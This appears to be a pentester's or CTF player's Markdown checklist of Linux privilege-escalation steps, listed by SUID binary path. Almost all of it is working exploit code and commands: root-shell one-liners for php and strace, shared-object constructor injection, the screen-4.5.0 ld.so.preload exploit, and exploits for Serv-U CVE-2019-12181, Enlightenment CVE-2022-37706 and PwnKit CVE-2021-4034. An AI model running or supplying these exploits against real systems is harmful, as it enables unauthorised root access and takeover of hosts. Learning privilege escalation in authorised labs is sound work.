
- /usr/bin/php7.4
	- [ ] `/usr/bin/php7.4 -r "posix_setuid(0); system('/bin/sh');"`
- /usr/bin/strace
	- [ ] `strace -o /dev/null /bin/sh -p`
- /var/www/html/wordpress/blog/wp-monitor
	- [ ] `strings /var/www/html/wordpress/blog/wp-monitor`
	` /home/ted/.lib/libsecurity.so`
	- [ ] `mkdir /home/ted/.lib `
		```
		echo '#include <stdio.h>
			#include <stdlib.h>
			static void inject() __attribute__((constructor)); 
			void inject() {
			system("chmod +s /usr/bin/bash");
			}' > libsecurity.c
		```
	- [ ] `gcc -fPIC -shared /home/ted/libsecurity.c -o /home/ted/.lib/libsecurity.so`
	- [ ] `/var/www/html/wordpress/blog/wp-monitor`
	- [ ] `/usr/bin/bash -p`
- /usr/local/bin/suid-so
	- [ ] `https://amanisher.medium.com/suid-sgid-shared-object-injection-linux-privilege-escalation-ecda5b05649b`
- /usr/local/bin/screen-4.5.0
	- [ ] https://www.exploit-db.com/exploits/41154
	- [ ] `/tmp/libhax.c`
		```
		#include <stdio.h>
		#include <sys/types.h>
		#include <unistd.h>
		__attribute__ ((__constructor__))
		void dropshell(void){
		    chown("/tmp/rootshell", 0, 0);
		    chmod("/tmp/rootshell", 04755);
		    unlink("/etc/ld.so.preload");
		    printf("[+] done!\n");
		}
		```
	- [ ] `gcc -fPIC -shared -ldl -o /tmp/libhax.so /tmp/libhax.c`
	- [ ] `rm -f /tmp/libhax.c`
		```
		#include <stdio.h>
		int main(void){
		    setuid(0);
		    setgid(0);
		    seteuid(0);
		    setegid(0);
		    execvp("/bin/sh", NULL, NULL);
		}
		```
	- [ ] `gcc -o /tmp/rootshell /tmp/rootshell.c`
	- [ ] `rm -f /tmp/rootshell.c`
	- [ ] `cd /etc`
	- [ ] `screen -D -m -L ld.so.preload echo -ne  "\x0a/tmp/libhax.so"`
	- [ ] `/tmp/rootshell`
- /usr/local/Serv-U/Serv-U
	- [ ] http://exploit-db.com/exploits/47009
		```
		#include <stdio.h>
		#include <unistd.h>
		#include <errno.h>
		
		int main()
		{       
		    char *vuln_args[] = {"\" ; id; echo 'opening root shell' ; /bin/sh; \"", "-prepareinstallation", NULL};
		    int ret_val = execv("/usr/local/Serv-U/Serv-U", vuln_args);
		    // if execv is successful, we won't reach here
		    printf("ret val: %d errno: %d\n", ret_val, errno);
		    return errno;
		}
		```
	- [ ] `gcc servu-pe-cve-2019-12181.c -o pe && ./pe`
- /usr/lib/x86_64-linux-gnu/enlightenment/utils/enlightenment_sys
	- [ ] https://github.com/MaherAzzouzi/CVE-2022-37706-LPE-exploit
		```
		#!/bin/bash
		
		echo "CVE-2022-37706"
		echo "[*] Trying to find the vulnerable SUID file..."
		echo "[*] This may take few seconds..."
		
		file=$(find / -name enlightenment_sys -perm -4000 2>/dev/null | head -1)
		if [[ -z ${file} ]]
		then
			echo "[-] Couldn't find the vulnerable SUID file..."
			echo "[*] Enlightenment should be installed on your system."
			exit 1
		fi
		
		echo "[+] Vulnerable SUID binary found!"
		echo "[+] Trying to pop a root shell!"
		mkdir -p /tmp/net
		mkdir -p "/dev/../tmp/;/tmp/exploit"
		
		echo "/bin/sh" > /tmp/exploit
		chmod a+x /tmp/exploit
		echo "[+] Enjoy the root shell :)"
		${file} /bin/mount -o noexec,nosuid,utf8,nodev,iocharset=utf8,utf8=0,utf8=1,uid=$(id -u), "/dev/../tmp/;/tmp/exploit" /tmp///net
		```
	- [ ] `chmod +x exploit.sh`
	- [ ] `./exploit.sh`
- /usr/bin/pkexec
	- [ ] https://medium.com/@shivam_bathla/exploiting-pwnkit-cve-2021-4034-ac5d6995c499
	- [ ] `which gcc`
	- [ ] `/usr/bin/pkexec --version`
	    pkexec version 0.105
	- [ ] `nano evil-so.c`
		```
		#include <stdio.h>
		#include <stdlib.h>
		#include <unistd.h>
		
		void gconv() {}
		
		void gconv_init() {
		    setuid(0);
		    setgid(0);
		    setgroups(0);
		
		    execve("/bin/sh", NULL, NULL);
		}
		```
	- [ ] `nano exploit.c`
		```
		#include <stdio.h>
		#include <stdlib.h>
		
		#define BIN "/usr/bin/pkexec"
		#define DIR "evildir"
		#define EVILSO "evil"
		
		int main()
		{
		    char *envp[] = {
		        DIR,
		        "PATH=GCONV_PATH=.",
		        "SHELL=ryaagard",
		        "CHARSET=ryaagard",
		        NULL
		    };
		    char *argv[] = { NULL };
		
		    system("mkdir GCONV_PATH=.");
		    system("touch GCONV_PATH=./" DIR " && chmod 777 GCONV_PATH=./" DIR);
		    system("mkdir " DIR);
		    system("echo 'module\tINTERNAL\t\t\tryaagard//\t\t\t" EVILSO "\t\t\t2' > " DIR "/gconv-modules");
		    system("cp " EVILSO ".so " DIR);
		
		    execve(BIN, argv, envp);
		
		    return 0;
		}
		```
	- [ ] `gcc -shared -o evil.so -fPIC evil-so.c`
	- [ ] `gcc exploit.c -o exploit`